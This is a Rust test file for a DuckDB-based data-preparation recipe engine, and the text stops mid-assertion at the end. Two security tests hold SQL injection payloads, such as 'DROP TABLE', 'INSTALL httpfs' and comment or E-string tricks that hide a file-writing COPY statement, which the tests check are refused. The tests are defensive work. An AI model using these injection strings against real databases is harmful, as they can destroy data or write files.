//! Recipes against real files through DuckDB.
#![allow(clippy::unwrap_used)]

use std::collections::HashMap;
use std::path::Path;

use hds_file_engine::analytics::AnalyticsSession;
use hds_file_engine::export::ExportFormat;
use hds_prep::recipe::*;
use hds_prep::*;

struct Fixture {
    _dir: tempfile::TempDir,
    orders: String,
    customers: String,
    more_orders: String,
    big: String,
    root: std::path::PathBuf,
}

fn fixture() -> Fixture {
    let dir = tempfile::tempdir().unwrap();
    let root = dir.path().to_path_buf();
    let orders = root.join("orders.csv");
    std::fs::write(
        &orders,
        "order_id,customer_id,status,amount,placed_at,note\n\
         1,10,paid,120.5,2024-01-05 10:00:00, first  order \n\
         2,11,paid,80,2024-01-20 12:30:00,\n\
         3,10,refunded,45,2024-02-02 09:15:00,Gift\n\
         4,12,PAID,200,2024-02-14 18:45:00,  \n\
         5,13,paid,,2024-03-01 08:00:00,late\n\
         6,10,paid,60,2024-03-09 16:20:00,gift\n\
         6,10,paid,60,2024-03-09 16:20:00,gift\n",
    )
    .unwrap();
    let customers = root.join("customers.csv");
    std::fs::write(
        &customers,
        "id,name,region\n10,Ana,North\n11,Bo,South\n12,Cy,North\n14,Di,East\n",
    )
    .unwrap();
    let more = root.join("more_orders.csv");
    std::fs::write(
        &more,
        "order_id,customer_id,status,amount,channel\n7,11,paid,30,web\n8,14,paid,99,shop\n",
    )
    .unwrap();
    let big = root.join("big.csv");
    let mut text = String::from("id,grp,val\n");
    for i in 0..5000 {
        text.push_str(&format!("{i},g{},{}\n", i % 7, (i * 37) % 1000));
    }
    std::fs::write(&big, text).unwrap();
    let s = |p: &Path| p.display().to_string();
    Fixture {
        orders: s(&orders),
        customers: s(&customers),
        more_orders: s(&more),
        big: s(&big),
        root,
        _dir: dir,
    }
}

fn source(id: &str, name: &str, path: &str) -> Source {
    Source {
        id: id.into(),
        name: name.into(),
        path: path.into(),
        ..Default::default()
    }
}

fn step(i: usize, kind: StepKind) -> Step {
    Step {
        id: format!("s{i}"),
        enabled: true,
        kind,
    }
}

fn recipe(f: &Fixture, kinds: Vec<StepKind>) -> Recipe {
    let mut r = Recipe::new("r1", "Orders", source("in", "orders", &f.orders));
    r.sources.push(source("cust", "customers", &f.customers));
    r.sources
        .push(source("more", "more orders", &f.more_orders));
    r.steps = kinds
        .into_iter()
        .enumerate()
        .map(|(i, k)| step(i, k))
        .collect();
    r
}

fn session() -> AnalyticsSession {
    AnalyticsSession::new().unwrap()
}

/// Rows at `at` as a vector of maps column → value, in result order.
fn rows(s: &AnalyticsSession, r: &Recipe, at: At) -> Vec<HashMap<String, Option<String>>> {
    let out = preview(s, r, at, 10_000).unwrap();
    assert!(!out.truncated);
    out.result
        .rows
        .iter()
        .map(|row| {
            out.result
                .columns
                .iter()
                .zip(row)
                .map(|(c, v)| (c.name.clone(), v.clone()))
                .collect()
        })
        .collect()
}

fn col(rows: &[HashMap<String, Option<String>>], name: &str) -> Vec<Option<String>> {
    rows.iter()
        .map(|r| {
            r.get(name)
                .cloned()
                .unwrap_or_else(|| panic!("no column {name}"))
        })
        .collect()
}

fn names(s: &AnalyticsSession, r: &Recipe) -> Vec<String> {
    preview(s, r, At::End, 1)
        .unwrap()
        .result
        .columns
        .iter()
        .map(|c| c.name.clone())
        .collect()
}

fn v(s: &str) -> Option<String> {
    Some(s.to_string())
}

#[test]
fn recipe_json_has_a_stable_shape_and_round_trips() {
    let f = fixture();
    let r = recipe(
        &f,
        vec![
            StepKind::Filter {
                combine: Combine::All,
                conditions: vec![Condition {
                    column: "status".into(),
                    op: CompareOp::Eq,
                    value: "paid".into(),
                }],
            },
            StepKind::Text {
                column: "note".into(),
                transform: TextOp::Replace {
                    find: "a".into(),
                    with: "b".into(),
                },
                new_column: String::new(),
            },
        ],
    );
    let json = serde_json::to_value(&r).unwrap();
    assert_eq!(json["format"], 1);
    assert_eq!(json["steps"][0]["op"], "filter");
    assert_eq!(json["steps"][0]["match"], "all");
    assert_eq!(json["steps"][0]["enabled"], true);
    assert_eq!(json["steps"][1]["op"], "text");
    assert_eq!(json["steps"][1]["text_op"], "replace");
    let back: Recipe = serde_json::from_value(json).unwrap();
    assert_eq!(back, r);
    // Defaults: `enabled` and optional fields may be left out.
    let minimal: Step = serde_json::from_str(r#"{"id":"x","op":"distinct"}"#).unwrap();
    assert!(minimal.enabled);
    assert_eq!(minimal.kind, StepKind::Distinct { columns: vec![] });
}

#[test]
fn compiles_to_one_query_with_a_cte_per_step() {
    let f = fixture();
    let mut r = recipe(
        &f,
        vec![
            StepKind::Remove {
                columns: vec!["note".into()],
            },
            StepKind::Sort {
                keys: vec![SortKey {
                    column: "amount".into(),
                    descending: true,
                }],
            },
        ],
    );
    let sql = compile(&r, None).unwrap().sql();
    assert!(sql.starts_with("WITH\n  \"src_0\" AS (\nSELECT * FROM read_csv_auto("));
    assert!(sql.contains("\"step_1\" AS (\nSELECT * EXCLUDE (\"note\") FROM \"src_0\""));
    assert!(sql.contains("ORDER BY \"amount\" DESC NULLS LAST"));
    assert!(sql.ends_with("SELECT * FROM \"step_2\""));
    // Only sources that steps use are read.
    assert!(!sql.contains("customers.csv"));
    // A disabled step is skipped; the next one reads the step before it.
    r.steps[0].enabled = false;
    let sql = compile(&r, None).unwrap().sql();
    assert!(!sql.contains("EXCLUDE"));
    assert!(sql.contains("FROM \"src_0\" ORDER BY"));
    // Up to a step, and the preview is the same text plus LIMIT.
    let plan = compile(&r, Some(0)).unwrap();
    assert_eq!(plan.preview_sql(50), format!("{}\nLIMIT 51", plan.sql()));
    assert!(compile(&r, Some(9)).is_err());
}

#[test]
fn every_step_kind_does_what_it_says() {
    let f = fixture();
    let s = session();
    let one = |kind: StepKind| rows(&s, &recipe(&f, vec![kind]), At::End);

    // Select keeps and orders; remove drops; rename renames.
    let r = recipe(
        &f,
        vec![StepKind::Select {
            columns: vec!["status".into(), "order_id".into()],
        }],
    );
    assert_eq!(names(&s, &r), vec!["status", "order_id"]);
    let r = recipe(
        &f,
        vec![StepKind::Remove {
            columns: vec!["note".into(), "placed_at".into()],
        }],
    );
    assert_eq!(
        names(&s, &r),
        vec!["order_id", "customer_id", "status", "amount"]
    );
    let r = recipe(
        &f,
        vec![StepKind::Rename {
            renames: vec![Rename {
                from: "amount".into(),
                to: "Total €".into(),
            }],
        }],
    );
    assert!(names(&s, &r).contains(&"Total €".to_string()));

    // Cast: values that do not convert become NULL, or fail the step.
    let out = one(StepKind::Cast {
        column: "status".into(),
        to: "integer".into(),
        on_error: CastError::Null,
    });
    assert!(col(&out, "status").iter().all(Option::is_none));
    let failing = recipe(
        &f,
        vec![StepKind::Cast {
            column: "status".into(),
            to: "INTEGER".into(),
            on_error: CastError::Fail,
        }],
    );
    assert!(preview(&s, &failing, At::End, 10).is_err());
    let out = one(StepKind::Cast {
        column: "amount".into(),
        to: "DECIMAL(10, 2)".into(),
        on_error: CastError::Null,
    });
    assert_eq!(col(&out, "amount")[0], v("120.50"));

    // Filter: all/any, text operators, and "is not" keeps missing values.
    let cond = |column: &str, op, value: &str| Condition {
        column: column.into(),
        op,
        value: value.into(),
    };
    let out = one(StepKind::Filter {
        combine: Combine::All,
        conditions: vec![
            cond("status", CompareOp::Eq, "paid"),
            cond("amount", CompareOp::Ge, "80"),
        ],
    });
    assert_eq!(col(&out, "order_id"), vec![v("1"), v("2")]);
    let out = one(StepKind::Filter {
        combine: Combine::Any,
        conditions: vec![
            cond("note", CompareOp::Contains, "ift"),
            cond("amount", CompareOp::IsNull, ""),
        ],
    });
    assert_eq!(col(&out, "order_id"), vec![v("3"), v("5"), v("6"), v("6")]);
    let out = one(StepKind::Filter {
        combine: Combine::All,
        conditions: vec![cond("amount", CompareOp::Ne, "60")],
    });
    assert_eq!(
        out.len(),
        5,
        "rows with a missing amount are kept by 'is not'"
    );
    let out = one(StepKind::Filter {
        combine: Combine::All,
        conditions: vec![cond("status", CompareOp::Matches, "^[A-Z]+$")],
    });
    assert_eq!(col(&out, "order_id"), vec![v("4")]);

    // Sort (missing values last) and distinct (all columns, or by key).
    let out = one(StepKind::Sort {
        keys: vec![SortKey {
            column: "amount".into(),
            descending: true,
        }],
    });
    assert_eq!(col(&out, "order_id").first().cloned().flatten(), v("4"));
    assert_eq!(col(&out, "order_id").last().cloned().flatten(), v("5"));
    assert_eq!(one(StepKind::Distinct { columns: vec![] }).len(), 6);
    let by_customer = one(StepKind::Distinct {
        columns: vec!["customer_id".into()],
    });
    assert_eq!(by_customer.len(), 4);
    let kept = by_customer
        .iter()
        .find(|r| r["customer_id"] == v("10"))
        .unwrap();
    assert_eq!(kept["order_id"], v("1"), "the row that sorts first is kept");

    // Missing values: fill with a value or the mean; drop rows.
    let out = one(StepKind::FillNull {
        columns: vec!["amount".into()],
        with: Fill::Value,
        value: "0".into(),
    });
    assert_eq!(col(&out, "amount")[4], v("0.0"));
    let out = one(StepKind::FillNull {
        columns: vec!["amount".into()],
        with: Fill::Mean,
        value: String::new(),
    });
    let mean = (120.5 + 80.0 + 45.0 + 200.0 + 60.0 + 60.0) / 6.0;
    assert_eq!(
        out[4]["amount"].as_deref().unwrap().parse::<f64>().unwrap(),
        mean
    );
    assert_eq!(
        one(StepKind::DropNulls {
            columns: vec!["amount".into()]
        })
        .len(),
        6
    );
    assert_eq!(
        one(StepKind::DropNulls { columns: vec![] }).len(),
        5,
        "rows with any missing value"
    );

    // Text: in place or into a new column.
    let text = |op: TextOp, new_column: &str| {
        one(StepKind::Text {
            column: "note".into(),
            transform: op,
            new_column: new_column.into(),
        })
    };
    assert_eq!(text(TextOp::Trim, "")[0]["note"], v("first  order"));
    assert_eq!(
        text(TextOp::CollapseSpaces, "")[0]["note"],
        v("first order")
    );
    assert_eq!(text(TextOp::Upper, "loud")[2]["loud"], v("GIFT"));
    assert_eq!(
        text(
            TextOp::Replace {
                find: "ift".into(),
                with: "IFT".into()
            },
            ""
        )[5]["note"],
        v("gIFT")
    );
    assert_eq!(
        text(
            TextOp::RegexReplace {
                pattern: "[aeiou]".into(),
                with: String::new()
            },
            ""
        )[4]["note"],
        v("lt")
    );
    assert_eq!(
        text(
            TextOp::Substring {
                start: 2,
                length: 3
            },
            ""
        )[2]["note"],
        v("ift")
    );
    assert_eq!(text(TextOp::Length, "len")[2]["len"], v("4"));
    let out = one(StepKind::Text {
        column: "order_id".into(),
        transform: TextOp::PadLeft {
            length: 4,
            fill: "0".into(),
        },
        new_column: "code".into(),
    });
    assert_eq!(out[0]["code"], v("0001"));
    let out = one(StepKind::Text {
        column: "placed_at".into(),
        transform: TextOp::SplitPart {
            delimiter: "-".into(),
            index: 2,
        },
        new_column: "m".into(),
    });
    assert_eq!(out[0]["m"], v("01"));

    // Dates.
    let date = |part, pattern: &str| {
        one(StepKind::Date {
            column: "placed_at".into(),
            part,
            pattern: pattern.into(),
            new_column: "d".into(),
        })
    };
    assert_eq!(date(DatePart::Month, "")[2]["d"], v("2"));
    assert_eq!(date(DatePart::Quarter, "")[4]["d"], v("1"));
    assert_eq!(date(DatePart::StartOfMonth, "")[1]["d"], v("2024-01-01"));
    assert_eq!(date(DatePart::Format, "%Y/%m")[3]["d"], v("2024/02"));
    let parsed = one(StepKind::Date {
        column: "status".into(),
        part: DatePart::Parse,
        pattern: "%Y".into(),
        new_column: "d".into(),
    });
    assert!(
        col(&parsed, "d").iter().all(Option::is_none),
        "text that does not match becomes missing"
    );

    // Standardise values; conditional and calculated columns.
    let out = one(StepKind::ReplaceValues {
        column: "status".into(),
        mappings: vec![Mapping {
            from: "PAID".into(),
            to: "paid".into(),
        }],
    });
    assert_eq!(
        col(&out, "status")
            .iter()
            .filter(|s| s.as_deref() == Some("paid"))
            .count(),
        6
    );
    let out = one(StepKind::Conditional {
        name: "size".into(),
        rules: vec![
            Rule {
                column: "amount".into(),
                op: CompareOp::Ge,
                value: "100".into(),
                result: "large".into(),
            },
            Rule {
                column: "amount".into(),
                op: CompareOp::IsNull,
                value: String::new(),
                result: "unknown".into(),
            },
        ],
        otherwise: Some("small".into()),
        result_type: String::new(),
    });
    assert_eq!(
        col(&out, "size"),
        vec![
            v("large"),
            v("small"),
            v("small"),
            v("large"),
            v("unknown"),
            v("small"),
            v("small")
        ]
    );
    let out = one(StepKind::Calculated {
        name: "with tax".into(),
        expression: "round(amount * 1.2, 2) -- VAT".into(),
    });
    assert_eq!(out[1]["with tax"], v("96.0"));

    // Group and aggregate.
    let grouped = recipe(
        &f,
        vec![
            StepKind::GroupBy {
                keys: vec!["customer_id".into()],
                aggregations: vec![
                    Aggregation {
                        function: AggFunction::Count,
                        column: String::new(),
                        name: "orders".into(),
                    },
                    Aggregation {
                        function: AggFunction::Sum,
                        column: "amount".into(),
                        name: "total".into(),
                    },
                    Aggregation {
                        function: AggFunction::CountDistinct,
                        column: "status".into(),
                        name: "statuses".into(),
                    },
                ],
            },
            StepKind::Sort {
                keys: vec![SortKey {
                    column: "customer_id".into(),
                    descending: false,
                }],
            },
        ],
    );
    let out = rows(&s, &grouped, At::End);
    assert_eq!(
        col(&out, "customer_id"),
        vec![v("10"), v("11"), v("12"), v("13")]
    );
    assert_eq!(col(&out, "orders"), vec![v("4"), v("1"), v("1"), v("1")]);
    assert_eq!(
        out[0]["total"].as_deref().unwrap().parse::<f64>().unwrap(),
        285.5
    );
    assert_eq!(out[0]["statuses"], v("2"));

    // Pivot (all values, or a fixed list) and unpivot.
    let pivot = recipe(
        &f,
        vec![
            StepKind::Pivot {
                column: "status".into(),
                value: "amount".into(),
                function: AggFunction::Sum,
                group_by: vec!["customer_id".into()],
                values: vec!["paid".into(), "refunded".into()],
            },
            StepKind::Sort {
                keys: vec![SortKey {
                    column: "customer_id".into(),
                    descending: false,
                }],
            },
        ],
    );
    assert_eq!(names(&s, &pivot), vec!["customer_id", "paid", "refunded"]);
    let out = rows(&s, &pivot, At::End);
    assert_eq!(
        out[0]["refunded"]
            .as_deref()
            .unwrap()
            .parse::<f64>()
            .unwrap(),
        45.0
    );
    let out = one(StepKind::Unpivot {
        columns: vec!["amount".into(), "customer_id".into()],
        name_column: "field".into(),
        value_column: "value".into(),
    });
    assert_eq!(
        out.len(),
        13,
        "one row per value; the missing amount is left out"
    );

    // Union by name with another file; joins of every kind.
    let out = one(StepKind::Union {
        sources: vec!["more".into()],
        distinct: false,
    });
    assert_eq!(out.len(), 9);
    assert_eq!(out[8]["channel"], v("shop"));
    assert_eq!(out[0]["channel"], None);
    let join = |kind, prefix: &str| {
        one(StepKind::Join {
            source: "cust".into(),
            kind,
            on: vec![JoinKey {
                left: "customer_id".into(),
                right: "id".into(),
            }],
            prefix: prefix.into(),
        })
    };
    let inner = join(JoinKind::Inner, "customer_");
    assert_eq!(inner.len(), 6);
    assert!(inner.iter().all(|r| r.contains_key("customer_name")));
    assert_eq!(join(JoinKind::Left, "c_").len(), 7);
    assert_eq!(
        join(JoinKind::Right, "c_").len(),
        7,
        "6 matches plus customer 14 without orders"
    );
    assert_eq!(join(JoinKind::Full, "c_").len(), 8);
    let semi = join(JoinKind::Semi, "");
    assert_eq!(semi.len(), 6);
    assert!(!semi[0].contains_key("name"), "a semi join adds no columns");
    assert_eq!(col(&join(JoinKind::Anti, ""), "order_id"), vec![v("5")]);
    let no_prefix = join(JoinKind::Inner, "");
    assert!(no_prefix[0].contains_key("region"));
    let cross = one(StepKind::Join {
        source: "cust".into(),
        kind: JoinKind::Cross,
        on: vec![],
        prefix: "c_".into(),
    });
    assert_eq!(cross.len(), 28);

    // Window functions and ranking.
    let ranked = recipe(
        &f,
        vec![
            StepKind::Window {
                name: "rank".into(),
                function: WindowFunction::Rank,
                column: String::new(),
                partition_by: vec!["customer_id".into()],
                order_by: vec![SortKey {
                    column: "amount".into(),
                    descending: true,
                }],
                n: 0,
            },
            StepKind::Window {
                name: "running".into(),
                function: WindowFunction::RunningSum,
                column: "amount".into(),
                partition_by: vec![],
                order_by: vec![SortKey {
                    column: "order_id".into(),
                    descending: false,
                }],
                n: 0,
            },
            StepKind::Sort {
                keys: vec![SortKey {
                    column: "order_id".into(),
                    descending: false,
                }],
            },
        ],
    );
    let out = rows(&s, &ranked, At::End);
    assert_eq!(
        col(&out, "rank")[..3],
        [v("1"), v("1"), v("4")],
        "customer 10: 120.5, 60, 60, 45"
    );
    assert_eq!(
        out[2]["running"]
            .as_deref()
            .unwrap()
            .parse::<f64>()
            .unwrap(),
        245.5
    );

    // Custom SQL reads the previous step as `input`, with or without its own WITH.
    let out = one(StepKind::Sql {
        query: "SELECT status, count(*) AS n FROM input GROUP BY status ORDER BY n DESC;".into(),
    });
    assert_eq!(out[0]["status"], v("paid"));
    let out = one(StepKind::Sql {
        query: "WITH big AS (SELECT * FROM input WHERE amount > 100) SELECT count(*) AS n FROM big"
            .into(),
    });
    assert_eq!(out[0]["n"], v("2"));
}

#[test]
fn sql_from_the_recipe_cannot_escape_its_place() {
    for bad in [
        "1) AS x, (2",
        "amount; DROP TABLE t",
        "'unclosed",
        "\"unclosed",
        "/* open comment",
        "E'\\'' ) --",
        "$$x$$",
        "(1",
        "",
    ] {
        assert!(check_fragment(0, bad).is_err(), "accepted {bad:?}");
    }
    for good in [
        "amount * 2",
        "(a + b) / 2 -- note",
        "'it''s'",
        "\"odd \"\" name\" || ';)'",
        "x;",
    ] {
        assert!(check_fragment(0, good).is_ok(), "refused {good:?}");
    }
    let f = fixture();
    let r = recipe(
        &f,
        vec![StepKind::Sql {
            query: "INSTALL httpfs".into(),
        }],
    );
    assert!(compile(&r, None).is_err());
    let r = recipe(
        &f,
        vec![StepKind::Sql {
            query: "DELETE FROM input".into(),
        }],
    );
    assert!(compile(&r, None).is_err(), "only queries that return rows");
    let r = recipe(
        &f,
        vec![StepKind::Cast {
            column: "amount".into(),
            to: "INTEGER); DROP TABLE x; --".into(),
            on_error: CastError::Null,
        }],
    );
    assert!(compile(&r, None).is_err(), "types come from a fixed list");
}

/// Security audit: SQL in a recipe (from a pulled project, say) that a
/// splitter without DuckDB's lexical rules reads as one query, but DuckDB
/// reads as several. Opening the recipe analyzes it, so nothing may run.
#[test]
fn recipe_sql_cannot_hide_statements_from_duckdb() {
    let f = fixture();
    let marker = f.root.join("written.txt");
    let target = marker.display().to_string().replace('\'', "''");
    let payloads = [
        // A nested comment hides a quote from a non-nesting reader.
        format!(
            "SELECT 1 AS a /* /* */ ' */ ) SELECT 1; COPY (SELECT 'x') TO '{target}'; \
             WITH \"step_1\" AS (SELECT 1 /* ' */"
        ),
        // An E-string straight after a number.
        format!("SELECT 1E'\\'; COPY (SELECT 'x') TO '{target}'; --'"),
        // Plain hiding attempts.
        format!("SELECT 1 /* /* */ */ ; COPY (SELECT 'x') TO '{target}'"),
    ];
    for query in &payloads {
        assert!(
            check_fragment(0, query).is_err(),
            "fragment accepted {query:?}"
        );
        let r = recipe(
            &f,
            vec![StepKind::Sql {
                query: query.clone(),
            }],
        );
        assert!(compile(&r, None).is_err(), "compiled {query:?}");
        let r = recipe(
            &f,
            vec![StepKind::Calculated {
                name: "c".into(),
                expression: query.clone(),
            }],
        );
        assert!(compile(&r, None).is_err(), "compiled {query:?}");
        let _ = analyze(&session(), &r);
        assert!(!marker.exists(), "{query:?} wrote a file");
    }
    // A WITH after a comment that holds a multi-byte character (this used to
    // panic) is merged with the step's input.
    let r = recipe(
        &f,
        vec![StepKind::Sql {
            query: "/*€*/WITH big AS (SELECT * FROM input) SELECT count(*) AS n FROM big".into(),
        }],
    );
    let plan = compile(&r, None).expect("compiles");
    assert!(plan.sql().contains("WITH \"input\""), "{}", plan.sql());
    let s = session();
    assert_eq!(rows(&s, &r, At::End)[0]["n"].as_deref(), Some("7"));
}

#[test]
fn analyze_reports_columns_per_step_and_the_first_failure() {
    let f = fixture();
    let s = session();
    let mut r = recipe(
        &f,
        vec![
            StepKind::Rename {
                renames: vec![Rename {
                    from: "amount".into(),
                    to: "total".into(),
                }],
            },
            StepKind::Filter {
                combine: Combine::All,
                conditions: vec![Condition {
                    column: "amount".into(),
                    op: CompareOp::Gt,
                    value: "10".into(),
                }],
            },
            StepKind::Remove {
                columns: vec!["note".into()],
            },
        ],
    );
    let states = analyze(&s, &r);
    assert_eq!(states.len(), 4);
    assert!(
        states[0]
            .columns
            .iter()
            .any(|c| c.name == "amount" && c.data_type == "DOUBLE")
    );
    assert!(states[1].columns.iter().any(|c| c.name == "total"));
    let message = states[2].error.as_deref().unwrap();
    assert!(message.contains("\"amount\""), "{message}");
    assert!(states[3].blocked);

    // Fixing the step clears it; a disabled step passes its input through.
    r.steps[1].kind = StepKind::Filter {
        combine: Combine::All,
        conditions: vec![Condition {
            column: "total".into(),
            op: CompareOp::Gt,
            value: "10".into(),
        }],
    };
    r.steps[2].enabled = false;
    let states = analyze(&s, &r);
    assert!(states.iter().all(|st| st.error.is_none() && !st.blocked));
    assert_eq!(states[3].columns, states[2].columns);

    // DuckDB's own errors are reported without the generated query.
    r.steps.push(step(
        9,
        StepKind::Calculated {
            name: "x".into(),
            expression: "no_such_function(total)".into(),
        },
    ));
    let states = analyze(&s, &r);
    let message = states[4].error.as_deref().unwrap();
    assert!(message.contains("no_such_function"), "{message}");
    assert!(!message.contains("LINE"), "{message}");

    // A missing source file is reported on the source.
    let mut gone = r.clone();
    gone.input.path = f.root.join("gone.csv").display().to_string();
    let states = analyze(&s, &gone);
    assert!(states[0].error.is_some());
    assert!(states[1..].iter().all(|st| st.blocked));
}

/// The plan's exit criterion: a preview returns exactly the rows a full run
/// returns, cut at the limit, at every step.
#[test]
fn previews_match_full_runs_at_every_step() {
    let f = fixture();
    let s = session();
    let mut r = Recipe::new("big", "Big", source("in", "big", &f.big));
    r.steps = vec![
        StepKind::Filter {
            combine: Combine::All,
            conditions: vec![Condition {
                column: "val".into(),
                op: CompareOp::Ge,
                value: "100".into(),
            }],
        },
        StepKind::Calculated {
            name: "double".into(),
            expression: "val * 2".into(),
        },
        StepKind::Sort {
            keys: vec![
                SortKey {
                    column: "val".into(),
                    descending: true,
                },
                SortKey {
                    column: "id".into(),
                    descending: false,
                },
            ],
        },
        StepKind::Window {
            name: "rn".into(),
            function: WindowFunction::RowNumber,
            column: String::new(),
            partition_by: vec!["grp".into()],
            order_by: vec![SortKey {
                column: "id".into(),
                descending: false,
            }],
            n: 0,
        },
        StepKind::GroupBy {
            keys: vec!["grp".into()],
            aggregations: vec![Aggregation {
                function: AggFunction::Sum,
                column: "val".into(),
                name: "total".into(),
            }],
        },
        StepKind::Sort {
            keys: vec![SortKey {
                column: "grp".into(),
                descending: false,
            }],
        },
    ]
    .into_iter()
    .enumerate()
    .map(|(i, k)| step(i, k))
    .collect();

    let ats = std::iter::once(At::Source)
        .chain((0..r.steps.len()).map(At::Step))
        .chain([At::End]);
    for at in ats {
        let full = s.run(&plan(&r, at).unwrap().sql(), 1_000_000).unwrap();
        assert!(!full.truncated);
        let total = full.result.rows.len();
        assert_eq!(count_rows(&s, &r, at).unwrap() as usize, total, "{at:?}");
        for limit in [1, 50, 4500, 10_000] {
            let p = preview(&s, &r, at, limit).unwrap();
            assert_eq!(p.result.columns, full.result.columns, "{at:?}");
            assert_eq!(p.truncated, total > limit, "{at:?} limit {limit}");
            assert_eq!(
                p.result.rows.len(),
                total.min(limit),
                "{at:?} limit {limit}"
            );
            let ordered = matches!(at, At::Step(2) | At::Step(5) | At::End);
            if ordered {
                assert_eq!(
                    p.result.rows[..],
                    full.result.rows[..total.min(limit)],
                    "{at:?} limit {limit}"
                );
            } else {
                // Without a sort the order is DuckDB's; the rows must still
                // all come from the full result.
                let mut pool: HashMap<&Vec<Option<String>>, usize> = HashMap::new();
                for row in &full.result.rows {
                    *pool.entry(row).or_default() += 1;
                }
                for row in &p.result.rows {
                    let n = pool
                        .get_mut(row)
                        .expect("a preview row that the full run does not have");
                    assert!(*n > 0);
                    *n -= 1;
                }
            }
        }
    }
}

#[test]
fn full_runs_write_every_row_and_never_replace_a_file_unasked() {
    let f = fixture();
    let s = session();
    let r = recipe(
        &f,
        vec![StepKind::Join {
            source: "cust".into(),
            kind: JoinKind::Left,
            on: vec![JoinKey {
                left: "customer_id".into(),
                right: "id".into(),
            }],
            prefix: "c_".into(),
        }],
    );
    let dest = f.root.join("out.parquet");
    let out = run_to_file(&s, &r, &dest, ExportFormat::Parquet, false).unwrap();
    assert!(out.written);
    assert_eq!(out.rows, count_rows(&s, &r, At::End).unwrap());
    let again = run_to_file(&s, &r, &dest, ExportFormat::Parquet, false).unwrap();
    assert!(again.already_exists && !again.written);
    // The written file holds the same rows as a full run.
    let check = Recipe::new(
        "c",
        "check",
        source("x", "out", &dest.display().to_string()),
    );
    let back = preview(&s, &check, At::End, 100).unwrap();
    assert_eq!(back.result.rows.len(), 7);
    assert!(back.result.columns.iter().any(|c| c.name == "c_region"));
}

#[test]
fn recipe_files_are_kept_in_the_project() {
    let f = fixture();
    let dir = f.root.join("recipes");
    let r = recipe(&f, vec![StepKind::Distinct { columns: vec![] }]);
    save_recipe(&dir, &r).unwrap();
    std::fs::write(dir.join("broken.hdr.json"), "{").unwrap();
    let list = list_recipes(&dir).unwrap();
    assert_eq!(list.len(), 2);
    let entry = list.iter().find(|e| e.id == "r1").unwrap();
    assert_eq!((entry.steps, entry.input.as_str()), (1, "orders"));
    assert!(
        list.iter()
            .find(|e| e.id == "broken")
            .unwrap()
            .error
            .is_some()
    );
    assert_eq!(load_recipe(&recipe_path(&dir, "r1").unwrap()).unwrap(), r);

    // Ids are file names: anything else is refused.
    assert!(recipe_path(&dir, "../x").is_err());
    // A newer format is refused rather than misread.
    let mut newer = serde_json::to_value(&r).unwrap();
    newer["format"] = 99.into();
    let newer_path = f.root.join("newer.hdr.json");
    std::fs::write(&newer_path, newer.to_string()).unwrap();
    assert!(matches!(
        load_recipe(&newer_path),
        Err(StoreError::TooNew(99))
    ));

    // Export never replaces; import gets a fresh id when taken.
    let exported = f.root.join("shared.hdr.json");
    export_recipe(&r, &exported).unwrap();
    assert!(export_recipe(&r, &exported).is_err());
    let imported = import_recipe(&dir, &exported).unwrap();
    assert_eq!(imported.id, "r1-2");

    // Delete moves the file to the history folder.
    let moved = delete_recipe(&dir, "r1").unwrap();
    assert!(moved.exists());
    assert!(!recipe_path(&dir, "r1").unwrap().exists());
    assert!(delete_recipe(&dir, "r1").is_err());
}

/// A workbook with an `orders` sheet (header row, mixed types) and a
/// `regions` sheet.
fn workbook(dir: &Path) -> String {
    use rust_xlsxwriter::Workbook as XlsxWriter;
    let mut wb = XlsxWriter::new();
    let sheet = wb.add_worksheet().set_name("orders").unwrap();
    for (c, h) in ["order_id", "customer_id", "amount", "paid", "code"]
        .iter()
        .enumerate()
    {
        sheet.write_string(0, c as u16, *h).unwrap();
    }
    let rows: [(f64, f64, f64, bool, &str); 3] = [
        (1.0, 10.0, 12.5, true, "A1"),
        (2.0, 11.0, 8.0, false, "7"),
        (3.0, 10.0, 30.25, true, "B"),
    ];
    for (r, (id, cust, amount, paid, code)) in rows.iter().enumerate() {
        let r = r as u32 + 1;
        sheet.write_number(r, 0, *id).unwrap();
        sheet.write_number(r, 1, *cust).unwrap();
        sheet.write_number(r, 2, *amount).unwrap();
        sheet.write_boolean(r, 3, *paid).unwrap();
        sheet.write_string(r, 4, *code).unwrap();
    }
    let regions = wb.add_worksheet().set_name("regions").unwrap();
    regions.write_string(0, 0, "id").unwrap();
    regions.write_string(0, 1, "region").unwrap();
    regions.write_number(1, 0, 10.0).unwrap();
    regions.write_string(1, 1, "North").unwrap();
    regions.write_number(2, 0, 11.0).unwrap();
    regions.write_string(2, 1, "South").unwrap();
    let path = dir.join("book.xlsx");
    wb.save(&path).unwrap();
    path.display().to_string()
}

/// Serves table sources from memory and counts reads.
struct FakeTables {
    reads: u32,
}

impl TableReader for FakeTables {
    fn read(
        &mut self,
        table: &TableSource,
        into: &mut hds_file_engine::stage::Stager<'_>,
    ) -> Result<(), PrepError> {
        self.reads += 1;
        if table.name != "accounts" {
            return Err(PrepError::Engine(format!("no table {}", table.name)));
        }
        let col = |n: &str, t: &str| hds_file_engine::cells::ColumnMeta {
            name: n.into(),
            data_type: t.into(),
        };
        into.columns(&[
            col("id", "INT4"),
            col("owner", "TEXT"),
            col("balance", "NUMERIC"),
        ])?;
        for (id, owner, balance) in [("10", "Ana", "5.5"), ("11", "Bo", "12"), ("12", "Cy", "")] {
            let balance = (!balance.is_empty()).then(|| balance.to_string());
            into.row(&[v(id), v(owner), balance])?;
        }
        Ok(())
    }
}

#[test]
fn spreadsheet_sheets_and_database_tables_are_sources() {
    let f = fixture();
    let book = workbook(&f.root);
    let s = session();
    let mut tables = FakeTables { reads: 0 };

    // A sheet as the input, typed from its cells, joined with another sheet.
    let mut r = Recipe::new(
        "r2",
        "Sheet",
        Source {
            id: "in".into(),
            name: "orders sheet".into(),
            path: book.clone(),
            sheet: "orders".into(),
            ..Default::default()
        },
    );
    r.sources.push(Source {
        id: "reg".into(),
        name: "regions".into(),
        path: book.clone(),
        sheet: "regions".into(),
        ..Default::default()
    });
    r.steps = vec![step(
        0,
        StepKind::Join {
            source: "reg".into(),
            kind: JoinKind::Left,
            on: vec![JoinKey {
                left: "customer_id".into(),
                right: "id".into(),
            }],
            prefix: String::new(),
        },
    )];
    let loaded = stage_sources(&s, &r, &mut tables, false).unwrap();
    assert_eq!(loaded.len(), 2);
    assert_eq!(loaded[0].rows, 3);
    assert!(loaded[0].text_columns.is_empty());
    let states = analyze(&s, &r);
    let types: Vec<(String, String)> = states[0]
        .columns
        .iter()
        .map(|c| (c.name.clone(), c.data_type.clone()))
        .collect();
    assert_eq!(
        types,
        vec![
            ("order_id".to_string(), "BIGINT".to_string()),
            ("customer_id".to_string(), "BIGINT".to_string()),
            ("amount".to_string(), "DOUBLE".to_string()),
